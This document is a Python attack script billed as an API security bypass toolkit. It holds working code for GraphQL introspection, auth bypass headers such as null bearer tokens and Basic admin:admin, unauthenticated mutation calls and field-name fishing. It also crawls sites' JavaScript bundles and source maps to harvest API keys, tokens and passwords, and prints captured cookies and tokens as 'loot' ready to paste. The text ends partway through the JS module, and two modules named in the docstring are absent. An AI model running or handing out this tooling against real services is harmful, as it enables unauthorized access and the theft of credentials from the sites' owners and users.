#!/usr/bin/env python3
"""
API Security Bypass Toolkit v1.0
For authorized security testing only.

Modules:
  1. graphql    -- GraphQL introspection + auth bypass
  2. jsextract  -- REST API key extraction from JS bundles
  3. bfla       -- Broken Function-Level Auth testing (IDOR + vertical escalation)
  4. massassign -- Mass Assignment / Parameter Binding exploit

Usage:
  python3 api_bypass.py graphql --url https://target.com/graphql
  python3 api_bypass.py jsextract --url https://target.com
  python3 api_bypass.py bfla --url https://target.com/api/users/{id} --id 123 --cookies "session=abc"
  python3 api_bypass.py massassign --url https://target.com/api/profile --method PUT --data '{"name":"test"}' --cookies "session=abc"
"""

import argparse
import sys
import json
import time
import re
import base64
import hashlib
import copy
from typing import Optional, List, Dict, Any
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("[!] requests not installed. Run: pip3 install requests --break-system-packages")
    sys.exit(1)

# Colors
class C:
    R = "\033[91m"
    G = "\033[92m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    W = "\033[97m"
    D = "\033[90m"
    X = "\033[0m"

BANNER = f"""
{C.M}\u256c\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557
\u2551   API Security Bypass Toolkit v1.0       \u2551
\u255a\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d{C.X}
"""


def build_session(cookies=None, headers=None, proxy=None):
    s = requests.Session()
    retry = Retry(total=2, backoff_factor=0.3, status_forcelist=[502, 503])
    adapter = HTTPAdapter(max_retries=retry)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "application/json, text/html, */*",
        "Accept-Language": "en-US,en;q=0.9",
    })
    if headers:
        s.headers.update(headers)
    if cookies:
        s.cookies.update(cookies)
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def parse_cookies(cookie_str):
    if not cookie_str:
        return {}
    cookies = {}
    for pair in cookie_str.split(";"):
        pair = pair.strip()
        if "=" in pair:
            k, v = pair.split("=", 1)
            cookies[k.strip()] = v.strip()
    return cookies


def parse_headers(header_list):
    if not header_list:
        return {}
    headers = {}
    for h in header_list:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    return headers


def detect_success(resp, success_text=None, fail_text=None):
    """Heuristic success detection."""
    if success_text and success_text.lower() in resp.text.lower():
        return True
    if fail_text and fail_text.lower() in resp.text.lower():
        return False
    if resp.status_code in (301, 302, 303) and resp.headers.get("Location"):
        loc = resp.headers["Location"].lower()
        if any(w in loc for w in ["dashboard", "home", "account", "profile", "welcome"]):
            return True
    body = resp.text.lower()
    fail_indicators = ["invalid", "unauthorized", "forbidden", "denied",
                       "error", "not found", "bad request", "expired"]
    if any(f in body for f in fail_indicators):
        return False
    success_indicators = ["success", "welcome", "authenticated", "logged in",
                          "dashboard", "data", "result"]
    if resp.status_code in (200, 201) and any(s in body for s in success_indicators):
        return True
    if resp.status_code in (200, 201, 204):
        return True
    if resp.status_code in (401, 403):
        return False
    return None


def extract_cookies(resp):
    """Extract cookies/tokens from Set-Cookie headers AND JSON body."""
    loot = {}
    try:
        raw_cookies = resp.raw.headers.getlist("Set-Cookie") if hasattr(resp.raw.headers, 'getlist') else []
    except Exception:
        raw_cookies = []
    if not raw_cookies and resp.headers.get("Set-Cookie"):
        raw_cookies = [resp.headers.get("Set-Cookie")]
    for cookie_header in raw_cookies:
        parts = cookie_header.split(";")[0]
        if "=" in parts:
            k, v = parts.split("=", 1)
            loot[k.strip()] = v.strip()
    for k, v in resp.cookies.items():
        loot[k] = v
    try:
        data = resp.json() if isinstance(resp.text, str) and resp.text.strip() else {}
        if isinstance(data, dict):
            token_keys = ["token", "access_token", "auth_token", "session_token",
                          "jwt", "bearer", "refresh_token", "id_token", "csrf",
                          "session_id", "sid", "api_key"]
            for key, value in data.items():
                if key.lower() in token_keys and isinstance(value, str):
                    loot[key] = value
                elif key.lower() == "cookies" and isinstance(value, dict):
                    loot.update(value)
                elif key.lower() in ("session", "auth", "credentials") and isinstance(value, dict):
                    loot.update(value)
    except (json.JSONDecodeError, ValueError, AttributeError):
        pass
    return loot


def print_loot(loot, label="CAPTURED"):
    """Print extracted cookies/tokens in a copyable format."""
    if not loot:
        return
    print(f"\n{C.G}[+] ====== {label} -- COOKIES & TOKENS ======{C.X}")
    for k, v in loot.items():
        print(f"{C.G}    {k}={v}{C.X}")
    cookie_str = "; ".join(f"{k}={v}" for k, v in loot.items())
    print(f"\n{C.G}[+] Cookie header (copy-paste):{C.X}")
    print(f"{C.G}    {cookie_str}{C.X}")


def save_output(data, output_path):
    if not output_path:
        return
    try:
        with open(output_path, "w") as f:
            json.dump(data, f, indent=2, default=str)
        print(f"\n{C.G}[+] Results saved to {output_path}{C.X}")
    except Exception as e:
        print(f"\n{C.R}[!] Failed to save output: {e}{C.X}")


# ======================================================================
# MODULE 1: GraphQL Introspection + Auth Bypass
# ======================================================================

INTROSPECTION_QUERY = """
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      kind
      name
      description
      fields(includeDeprecated: true) {
        name
        description
        args {
          name
          type { kind name ofType { kind name ofType { kind name ofType { kind name } } } }
          defaultValue
        }
        type { kind name ofType { kind name ofType { kind name ofType { kind name } } } }
        isDeprecated
        deprecationReason
      }
      inputFields {
        name
        type { kind name ofType { kind name ofType { kind name } } }
        defaultValue
      }
      interfaces { name }
      enumValues(includeDeprecated: true) { name description isDeprecated }
      possibleTypes { name }
    }
    directives {
      name
      description
      locations
      args {
        name
        type { kind name ofType { kind name } }
        defaultValue
      }
    }
  }
}
"""

INTROSPECTION_BYPASS_VARIANTS = [
    {"method": "POST", "content_type": "application/json",
     "body": lambda q: json.dumps({"query": q}), "label": "POST application/json"},
    {"method": "GET", "content_type": None,
     "body": None, "label": "GET with query param"},
    {"method": "POST", "content_type": "application/graphql",
     "body": lambda q: q, "label": "POST application/graphql"},
    {"method": "POST", "content_type": "application/x-www-form-urlencoded",
     "body": lambda q: urlencode({"query": q}), "label": "POST form-urlencoded"},
    {"method": "POST", "content_type": "application/json",
     "body": lambda q: json.dumps({"query": "{ schema: __schema { queryType { name } types { name kind fields { name } } } }"}),
     "label": "POST aliased __schema"},
    {"method": "POST", "content_type": "application/json",
     "body": lambda q: json.dumps({"query": '{ __type(name: "Query") { name fields { name type { name kind } } } }'}),
     "label": "POST __type(Query)"},
    {"method": "POST", "content_type": "application/json",
     "body": lambda q: json.dumps({"query": '{ __type(name: "Mutation") { name fields { name type { name kind } args { name type { name } } } } }'}),
     "label": "POST __type(Mutation)"},
]


def resolve_type(t):
    if t is None:
        return "?"
    kind = t.get("kind", "")
    name = t.get("name")
    of_type = t.get("ofType")
    if kind == "NON_NULL":
        return resolve_type(of_type) + "!"
    elif kind == "LIST":
        return "[" + resolve_type(of_type) + "]"
    elif name:
        return name
    return "?"


def print_schema_summary(schema):
    types = schema.get("types", [])
    query_type_name = (schema.get("queryType") or {}).get("name", "Query")
    mutation_type_name = (schema.get("mutationType") or {}).get("name")
    subscription_type_name = (schema.get("subscriptionType") or {}).get("name")

    print(f"\n{C.W}[*] Schema Summary:{C.X}")
    print(f"    Query type:        {query_type_name}")
    print(f"    Mutation type:     {mutation_type_name or 'None'}")
    print(f"    Subscription type: {subscription_type_name or 'None'}")

    user_types = [t for t in types if not t["name"].startswith("__") and t["kind"] in ("OBJECT", "INPUT_OBJECT", "ENUM")]
    print(f"    User-defined types: {len(user_types)}")

    query_type = next((t for t in types if t.get("name") == query_type_name), None)
    if query_type and query_type.get("fields"):
        print(f"\n{C.B}  -- Queries --{C.X}")
        for field in query_type["fields"]:
            args_str = ""
            if field.get("args"):
                args_parts = [f"{a['name']}: {resolve_type(a['type'])}" for a in field["args"]]
                args_str = f"({', '.join(args_parts)})"
            ret_type = resolve_type(field.get("type", {}))
            print(f"    {C.G}{field['name']}{args_str}{C.D} -> {ret_type}{C.X}")

    if mutation_type_name:
        mutation_type = next((t for t in types if t.get("name") == mutation_type_name), None)
        if mutation_type and mutation_type.get("fields"):
            print(f"\n{C.B}  -- Mutations --{C.X}")
            for field in mutation_type["fields"]:
                args_str = ""
                if field.get("args"):
                    args_parts = [f"{a['name']}: {resolve_type(a['type'])}" for a in field["args"]]
                    args_str = f"({', '.join(args_parts)})"
                ret_type = resolve_type(field.get("type", {}))
                print(f"    {C.Y}{field['name']}{args_str}{C.D} -> {ret_type}{C.X}")

    if subscription_type_name:
        sub_type = next((t for t in types if t.get("name") == subscription_type_name), None)
        if sub_type and sub_type.get("fields"):
            print(f"\n{C.B}  -- Subscriptions --{C.X}")
            for field in sub_type["fields"]:
                print(f"    {C.M}{field['name']}{C.X}")

    print(f"\n{C.B}  -- Custom Types --{C.X}")
    for t in user_types:
        kind_label = t["kind"]
        fields = t.get("fields") or t.get("inputFields") or t.get("enumValues") or []
        field_names = [f.get("name", "?") for f in fields[:8]]
        more = f" +{len(fields)-8} more" if len(fields) > 8 else ""
        print(f"    {C.D}[{kind_label:12s}]{C.X} {t['name']}: {', '.join(field_names)}{more}")


def cmd_graphql(args):
    print(f"\n{C.B}[*] GraphQL Introspection + Auth Bypass{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "introspection": None, "auth_bypass": [],
               "batching": None, "mutations": [], "suggestions": []}
    schema = None

    # Step 1: Introspection
    print(f"{C.Y}[*] Step 1: Attempting introspection...{C.X}\n")

    for variant in INTROSPECTION_BYPASS_VARIANTS:
        label = variant["label"]
        try:
            if variant["method"] == "GET":
                resp = session.get(args.url, params={"query": INTROSPECTION_QUERY.strip()},
                                   timeout=args.timeout, allow_redirects=False)
            else:
                headers_extra = {}
                if variant["content_type"]:
                    headers_extra["Content-Type"] = variant["content_type"]
                body = variant["body"](INTROSPECTION_QUERY.strip()) if variant["body"] else ""
                resp = session.post(args.url, data=body, headers=headers_extra,
                                    timeout=args.timeout, allow_redirects=False)

            has_schema = False
            try:
                data = resp.json()
                if "data" in data:
                    s = data["data"].get("__schema") or data["data"].get("schema")
                    if s and (s.get("types") or s.get("queryType")):
                        has_schema = True
                        schema = s
                    t = data["data"].get("__type")
                    if t and t.get("fields"):
                        has_schema = True
                        if not schema:
                            schema = {"types": [t], "queryType": {"name": "Query"}}
            except (json.JSONDecodeError, ValueError, AttributeError):
                pass

            if has_schema:
                print(f"  {C.G}[V INTROSPECTION] {label:35s} | Status: {resp.status_code} | Len: {len(resp.text)}{C.X}")
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"GRAPHQL INTROSPECTION LOOT ({label})")
            else:
                blocked = "__schema" in resp.text.lower() and ("disable" in resp.text.lower() or "not allowed" in resp.text.lower())
                tag = "X BLOCKED" if blocked else "X failed"
                print(f"  {C.D}[{tag:14s}] {label:35s} | Status: {resp.status_code} | Len: {len(resp.text)}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {label:35s} | {e}{C.X}")

    if schema:
        print_schema_summary(schema)
        results["introspection"] = schema

    # Step 2: Auth bypass patterns
    print(f"\n{C.Y}[*] Step 2: Testing auth bypass patterns...{C.X}\n")

    test_query = '{ __typename }'
    if schema:
        query_type_name = (schema.get("queryType") or {}).get("name", "Query")
        qt = next((t for t in schema.get("types", []) if t.get("name") == query_type_name), None)
        if qt and qt.get("fields"):
            first_field = qt["fields"][0]["name"]
            test_query = '{ ' + first_field + ' }'

    auth_patterns = [
        ("No auth header", {"Authorization": ""}),
        ("Empty bearer", {"Authorization": "Bearer "}),
        ("Bearer null", {"Authorization": "Bearer null"}),
        ("Bearer undefined", {"Authorization": "Bearer undefined"}),
        ("Bearer true", {"Authorization": "Bearer true"}),
        ("Basic admin:admin", {"Authorization": "Basic " + base64.b64encode(b"admin:admin").decode()}),
        ("X-API-Key: null", {"X-API-Key": "null"}),
        ("X-Forwarded-For bypass", {"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"}),
    ]

    for name, extra_headers in auth_patterns:
        try:
            s2 = build_session(proxy=args.proxy)
            s2.headers.update(extra_headers)
            payload = json.dumps({"query": test_query})
            resp = s2.post(args.url, data=payload,
                          headers={"Content-Type": "application/json"},
                          timeout=args.timeout, allow_redirects=False)

            success = detect_success(resp, args.success_text, args.fail_text)
            if success is True:
                color, tag = C.G, "V BYPASS!"
            elif success is False:
                color, tag = C.D, "X rejected"
            else:
                color, tag = C.Y, "? check"

            print(f"  {color}[{tag:12s}] {name:30s} | Status: {resp.status_code} | Len: {len(resp.text)}{C.X}")

            if success is True:
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"AUTH BYPASS LOOT ({name})")
                results["auth_bypass"].append({"pattern": name, "status": resp.status_code, "length": len(resp.text)})

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {name:30s} | {e}{C.X}")

    # Step 3: Query batching
    print(f"\n{C.Y}[*] Step 3: Testing query batching (rate limit / per-query auth bypass)...{C.X}\n")

    batch_payload = [
        {"query": "{ __typename }"},
        {"query": test_query},
        {"query": '{ __schema { queryType { name } } }'},
    ]

    try:
        resp = session.post(args.url, json=batch_payload,
                           headers={"Content-Type": "application/json"},
                           timeout=args.timeout, allow_redirects=False)
        try:
            data = resp.json()
            if isinstance(data, list) and len(data) > 1:
                print(f"  {C.G}[V BATCHING SUPPORTED] Server accepted {len(data)} batched queries!{C.X}")
                print(f"  {C.G}    -> Can bypass per-query rate limits and auth{C.X}")
                for i, item in enumerate(data):
                    has_data = bool(item.get("data"))
                    has_errors = bool(item.get("errors"))
                    print(f"  {C.D}    Query {i+1}: data={has_data} errors={has_errors}{C.X}")
                results["batching"] = {"supported": True, "count": len(data)}
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, "BATCHING LOOT")
            else:
                print(f"  {C.Y}[?] Response is not a list -- batching may not be supported{C.X}")
                results["batching"] = {"supported": False}
        except (json.JSONDecodeError, ValueError):
            print(f"  {C.D}[X] Non-JSON response -- batching not supported{C.X}")
            results["batching"] = {"supported": False}
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[ERROR] {e}{C.X}")

    # Step 4: Mutation abuse
    if schema:
        mutation_type_name = (schema.get("mutationType") or {}).get("name")
        if mutation_type_name:
            mut_type = next((t for t in schema.get("types", []) if t.get("name") == mutation_type_name), None)
            if mut_type and mut_type.get("fields"):
                print(f"\n{C.Y}[*] Step 4: Testing mutation access without proper auth...{C.X}\n")

                s_noauth = build_session(proxy=args.proxy)
                for mutation in mut_type["fields"][:10]:
                    mut_name = mutation["name"]
                    args_parts = []
                    for a in (mutation.get("args") or []):
                        type_name = resolve_type(a["type"]).rstrip("!")
                        if type_name in ("String", "ID"):
                            args_parts.append(f'{a["name"]}: "test"')
                        elif type_name == "Int":
                            args_parts.append(f'{a["name"]}: 1')
                        elif type_name == "Boolean":
                            args_parts.append(f'{a["name"]}: true')
                        elif type_name == "Float":
                            args_parts.append(f'{a["name"]}: 1.0')
                        else:
                            args_parts.append(f'{a["name"]}: null')

                    args_str = f"({', '.join(args_parts)})" if args_parts else ""
                    query = f'mutation {{ {mut_name}{args_str} }}'

                    try:
                        resp = s_noauth.post(args.url,
                                            json={"query": query},
                                            headers={"Content-Type": "application/json"},
                                            timeout=args.timeout, allow_redirects=False)

                        try:
                            data = resp.json()
                            has_data = bool(data.get("data") and data["data"].get(mut_name) is not None)
                            has_errors = bool(data.get("errors"))
                            auth_error = has_errors and any(
                                "auth" in str(e).lower() or "permission" in str(e).lower() or "denied" in str(e).lower()
                                for e in data.get("errors", [])
                            )
                        except (json.JSONDecodeError, ValueError):
                            has_data = False
                            has_errors = False
                            auth_error = False

                        if has_data and not auth_error:
                            print(f"  {C.G}[V ACCESSIBLE] {mut_name:30s} | Status: {resp.status_code}{C.X}")
                            results["mutations"].append({"name": mut_name, "accessible": True, "query": query})
                            loot = extract_cookies(resp)
                            if loot:
                                print_loot(loot, f"MUTATION LOOT ({mut_name})")
                        elif auth_error:
                            print(f"  {C.D}[X auth required] {mut_name:30s} | Status: {resp.status_code}{C.X}")
                        else:
                            print(f"  {C.Y}[? check] {mut_name:30s} | Status: {resp.status_code} | Len: {len(resp.text)}{C.X}")

                    except requests.exceptions.RequestException as e:
                        print(f"  {C.R}[ERROR] {mut_name:30s} | {e}{C.X}")
    else:
        print(f"\n{C.D}[*] Step 4: Skipping mutation tests -- no schema discovered{C.X}")

    # Step 5: Field suggestion exploitation
    print(f"\n{C.Y}[*] Step 5: Field suggestion exploitation...{C.X}\n")

    suggestion_probes = [
        '{ usre }', '{ admi }', '{ secre }', '{ passw }', '{ toke }',
        '{ delet }', '{ creat }', '{ intern }', '{ debug }', '{ hidde }',
    ]

    for probe in suggestion_probes:
        try:
            resp = session.post(args.url,
                               json={"query": probe},
                               headers={"Content-Type": "application/json"},
                               timeout=args.timeout, allow_redirects=False)
            try:
                data = resp.json()
                errors = data.get("errors", [])
                for err in errors:
                    msg = err.get("message", "")
                    if "did you mean" in msg.lower() or "suggest" in msg.lower():
                        suggested = re.findall(r'"([^"]+)"', msg)
                        if suggested:
                            print(f"  {C.G}[V SUGGESTION] Probe {probe:15s} -> found: {', '.join(suggested)}{C.X}")
                            results["suggestions"].extend(suggested)
            except (json.JSONDecodeError, ValueError):
                pass
        except requests.exceptions.RequestException:
            pass

    if not results["suggestions"]:
        print(f"  {C.D}[*] No field suggestions leaked{C.X}")
    else:
        unique_suggestions = sorted(set(results["suggestions"]))
        print(f"\n{C.G}[+] All discovered field names via suggestions:{C.X}")
        for s in unique_suggestions:
            print(f"    {C.G}-> {s}{C.X}")

    # Summary
    print(f"\n{C.B}{'=' * 55}")
    print(f"  GRAPHQL SCAN SUMMARY")
    print(f"{'=' * 55}{C.X}")
    print(f"  Introspection:     {'V Schema dumped' if schema else 'X Blocked'}")
    print(f"  Auth bypasses:     {len(results['auth_bypass'])} found")
    batching_status = results.get('batching', {})
    print(f"  Batching:          {'V Supported' if batching_status.get('supported') else 'X Not supported'}")
    print(f"  Exposed mutations: {len(results['mutations'])}")
    print(f"  Leaked fields:     {len(set(results.get('suggestions', [])))}")

    save_output(results, args.output)


# ======================================================================
# MODULE 2: JS Extract -- API Key Extraction from JS Bundles
# ======================================================================

SECRET_PATTERNS = [
    ("AWS Access Key ID",          r'(?:AKIA|ABIA|ACCA|ASIA)[0-9A-Z]{16}', "critical"),
    ("AWS Secret Access Key",      r'(?:aws_secret_access_key|aws_secret)\s*[:=]\s*["\']?([A-Za-z0-9/+=]{40})["\']?', "critical"),
    ("Google API Key",             r'AIza[0-9A-Za-z\-_]{35}', "high"),
    ("Google OAuth Client Secret", r'(?:client_secret|GOCSPX)["\s:=]+([A-Za-z0-9\-_]{24,})', "high"),
    ("Firebase Config",            r'(?:apiKey|authDomain|databaseURL|storageBucket|messagingSenderId|appId)\s*[:=]\s*["\']([^"\']+)["\']', "medium"),
    ("Stripe Secret Key",         r'sk_live_[0-9a-zA-Z]{24,}', "critical"),
    ("Stripe Publishable Key",    r'pk_live_[0-9a-zA-Z]{24,}', "low"),
    ("Stripe Test Key",           r'[sr]k_test_[0-9a-zA-Z]{24,}', "low"),
    ("JWT Token",                  r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}', "high"),
    ("Bearer Token",               r'[Bb]earer\s+([A-Za-z0-9_\-.]{20,})', "high"),
    ("Basic Auth",                 r'[Bb]asic\s+([A-Za-z0-9+/=]{10,})', "medium"),
    ("API Key (generic)",          r'(?:api[_-]?key|apikey|api_token|api_secret)\s*[:=]\s*["\']?([A-Za-z0-9_\-]{16,})["\']?', "high"),
    ("Secret Key (generic)",       r'(?:secret[_-]?key|SECRET_KEY|secretKey)\s*[:=]\s*["\']?([A-Za-z0-9_\-]{8,})["\']?', "high"),
    ("Password (hardcoded)",       r'(?:password|passwd|pwd)\s*[:=]\s*["\']([^"\']{4,})["\']', "critical"),
    ("OAuth Client Secret",        r'(?:client_secret|CLIENT_SECRET)\s*[:=]\s*["\']?([A-Za-z0-9_\-]{16,})["\']?', "high"),
    ("OAuth Client ID",            r'(?:client_id|CLIENT_ID)\s*[:=]\s*["\']?([A-Za-z0-9_\-]{16,})["\']?', "medium"),
    ("Private Key",                r'-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----', "critical"),
    ("Slack Token",                r'xox[baprs]-[0-9]{10,}-[0-9]{10,}-[a-zA-Z0-9]{10,}', "critical"),
    ("Slack Webhook",              r'https://hooks\.slack\.com/services/T[A-Z0-9]{8}/B[A-Z0-9]{8}/[a-zA-Z0-9]{24}', "high"),
    ("Discord Token",              r'(?:discord[_-]?token|DISCORD_TOKEN)\s*[:=]\s*["\']?([A-Za-z0-9._-]{50,})["\']?', "critical"),
    ("Discord Webhook",            r'https://discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_-]+', "high"),
    ("Twilio Account SID",        r'AC[a-f0-9]{32}', "high"),
    ("Twilio Auth Token",          r'(?:twilio[_-]?(?:auth[_-]?)?token)\s*[:=]\s*["\']?([a-f0-9]{32})["\']?', "critical"),
    ("SendGrid API Key",          r'SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}', "critical"),
    ("GitHub Token",               r'(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9_]{36,}', "critical"),
    ("Heroku API Key",             r'[hH]eroku.*[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}', "high"),
    ("Mailgun API Key",            r'key-[0-9a-zA-Z]{32}', "high"),
    ("Authorization Header",       r'["\']?[Aa]uthorization["\']?\s*[:=]\s*["\']([^"\']{10,})["\']', "high"),
    ("Internal API Endpoint",      r'(?:https?://(?:localhost|127\.0\.0\.1|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+)[:\d]*[/\w.-]*)', "medium"),
    ("API Endpoint Path",          r'["\'](?:/api/v[0-9]+/[a-zA-Z0-9/_-]+)["\']', "low"),
    ("Database Connection String", r'(?:mongodb|postgres|mysql|redis|amqp)(?:\+\w+)?://[^\s"\']+', "critical"),
]

SEVERITY_COLORS = {
    "critical": C.R,
    "high": C.Y,
    "medium": C.B,
    "low": C.D,
}


def decode_obfuscated_strings(js_content):
    decoded = []
    b64_pattern = re.findall(r'atob\s*\(\s*["\']([A-Za-z0-9+/=]+)["\']\s*\)', js_content)
    for b64 in b64_pattern:
        try:
            d = base64.b64decode(b64).decode(errors="replace")
            if len(d) > 3 and d.isprintable():
                decoded.append(("base64 (atob)", b64, d))
        except Exception:
            pass
    hex_pattern = re.findall(r'["\']((\\x[0-9a-fA-F]{2}){4,})["\']', js_content)
    for hex_str, _ in hex_pattern:
        try:
            d = bytes.fromhex(hex_str.replace("\\x", "")).decode(errors="replace")
            if len(d) > 3 and d.isprintable():
                decoded.append(("hex encoded", hex_str[:40], d))
        except Exception:
            pass
    unicode_pattern = re.findall(r'["\']((\\u[0-9a-fA-F]{4}){4,})["\']', js_content)
    for uni_str, _ in unicode_pattern:
        try:
            d = uni_str.encode().decode("unicode_escape")
            if len(d) > 3 and d.isprintable():
                decoded.append(("unicode escape", uni_str[:40], d))
        except Exception:
            pass
    return decoded


def find_js_files(session, url, timeout):
    js_urls = set()
    try:
        resp = session.get(url, timeout=timeout, allow_redirects=True)
        html = resp.text
        for match in re.finditer(r'<script[^>]+src\s*=\s*["\']([^"\']+)["\']', html, re.I):
            src = match.group(1)
            full_url = urljoin(url, src)
            if full_url.endswith(".js") or ".js?" in full_url or "javascript" in src.lower():
                js_urls.add(full_url)
        for match in re.finditer(r'(?:href|src|url)\s*[:=]\s*["\']([^"\']*\.js(?:\?[^"\']*)?)["\']', html, re.I):
            full_url = urljoin(url, match.group(1))
            js_urls.add(full_url)
        for match in re.finditer(r'["\']([^"\']*(?:chunk|bundle|vendor|app|main)[^"\']*\.js(?:\?[^"\']*)?)["\']', html, re.I):
            full_url = urljoin(url, match.group(1))
            js_urls.add(full_url)
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Failed to crawl {url}: {e}{C.X}")
    return sorted(js_urls)


def scan_js_content(js_content, source_url):
    findings = []
    for name, pattern, severity in SECRET_PATTERNS:
        for match in re.finditer(pattern, js_content, re.I):
            value = match.group(0)
            if match.lastindex:
                value = match.group(1)
            start = max(0, match.start() - 60)
            end = min(len(js_content), match.end() + 60)
            context = js_content[start:end].replace("\n", " ").strip()
            findings.append({
                "name": name,
                "value": value,
                "severity": severity,
                "source": source_url,
                "context": context,
            })
    return findings


def cmd_jsextract(args):
    print(f"\n{C.B}[*] JS API Key Extraction{C.X}")
    print(f"{C.D}    Target: {args.url or args.js_url}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy,
    )

    all_findings = []
    js_urls = []
    results = {"target": args.url or args.js_url, "js_files": [],
               "findings": [], "source_maps": [], "decoded_strings": []}

    if args.js_url:
        js_urls = [args.js_url]
    else:
        print(f"{C.Y}[*] Crawling {args.url} for JS files...{C.X}\n")
        js_urls = find_js_files(session, args.url, args.timeout)

    if not js_urls:
        print(f"  {C.Y}[*] No JS files found via crawling. Trying common paths...{C.X}")
        common_paths = ["/static/js/main.js", "/static/js/app.js", "/js/app.js",
                        "/assets/js/app.js", "/dist/bundle.js", "/build/static/js/main.js"]
        base = args.url.rstrip("/")
        for path in common_paths:
            try:
                resp = session.head(urljoin(base, path), timeout=args.timeout, allow_redirects=True)
                if resp.status_code == 200 and "javascript" in resp.headers.get("Content-Type", "").lower():
                    js_urls.append(urljoin(base, path))
            except Exception:
                pass

    print(f"  {C.W}[*] Found {len(js_urls)} JS file(s){C.X}")
    for u in js_urls:
        print(f"    {C.D}-> {u}{C.X}")
    results["js_files"] = js_urls

    for js_url in js_urls:
        print(f"\n{C.Y}[*] Scanning: {js_url}{C.X}")
        try:
            resp = session.get(js_url, timeout=args.timeout, allow_redirects=True)
            if resp.status_code != 200:
                print(f"  {C.R}[!] HTTP {resp.status_code}{C.X}")
                continue
            js_content = resp.text
            print(f"  {C.D}    Size: {len(js_content):,} bytes{C.X}")

            map_match = re.search(r'//[#@]\s*sourceMappingURL\s*=\s*(\S+)', js_content)
            if map_match:
                map_path = map_match.group(1)
                map_url = urljoin(js_url, map_path)
                print(f"  {C.G}[+] Source map detected: {map_url}{C.X}")
                results["source_maps"].append(map_url)
                try:
                    map_resp = session.get(map_url, timeout=args.timeout)
                    if map_resp.status_code == 200:
                        print(f"  {C.G}[+] Source map downloaded ({len(map_resp.text):,} bytes){C.X}")
                        map_findings = scan_js_content(map_resp.text, map_url)
                        all_findings.extend(map_findings)
                except Exception:
                    pass
            else:
                try:
                    map_try = session.head(js_url + ".map", timeout=args.timeout)
                    if map_try.status_code == 200:
                        print(f"  {C.G}[+] Source map found at {js_url}.map{C.X}")
                        results["source_maps"].append(js_url + ".map")
                except Exception:
                    pass

            decoded_strings = decode_obfuscated_strings(js_content)
            if decoded_strings:
                print(f"  {C.Y}[*] Decoded {len(decoded_strings)} obfuscated string(s):{C.X}")
                for dtype, orig, dec in decoded_strings[:10]:
                    print(f"    {C.Y}[{dtype}] {orig[:30]}... -> {dec[:60]}{C.X}")
                    for d_find in scan_js_content(dec, f"{js_url} (decoded {dtype})"):
                        all_findings.append(d_find)
                results["decoded_strings"].extend([{"type": d[0], "original": d[1], "decoded": d[2]} for d in decoded_strings])

            findings = scan_js_content(js_content, js_url)
            all_findings.extend(findings)

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[!] Failed to fetch: {e}{C.X}")

    seen = set()
    unique_findings = []
    for f in all_findings:
        key = f"{f['name']}:{f['value']}"
        if key not in seen:
            seen.add(key)
            unique_findings.append(f)

    severity_order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    unique_findings.sort(key=lambda x: severity_order.get(x["severity"], 99))

    print(f"\n{C.B}{'=' * 55}")
    print(f"  JS EXTRACTION RESULTS -- {len(unique_findings)} secret(s) found")
    print(f"{'=' * 55}{C.X}\n")

    for f in unique_findings:
        sev = f["severity"].upper()
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{sev:8s}] {f['name']}{C.X}")
        print(f"  {color}    Value:   {f['value'][:120]}{C.X}")
        print(f"  {C.D}    Context: ...{f['context'][:100]}...{C.X}")
        print(f"  {C.D}    Source:  {f['source']}{C.X}")
        print()

    counts = {}
    for f in unique_findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1

    print(f"{C.B}  Summary:{C.X}")
    for sev in ["critical", "high", "medium", "low"]:
        if sev in counts:
            color = SEVERITY_COLORS.get(sev, C.D)
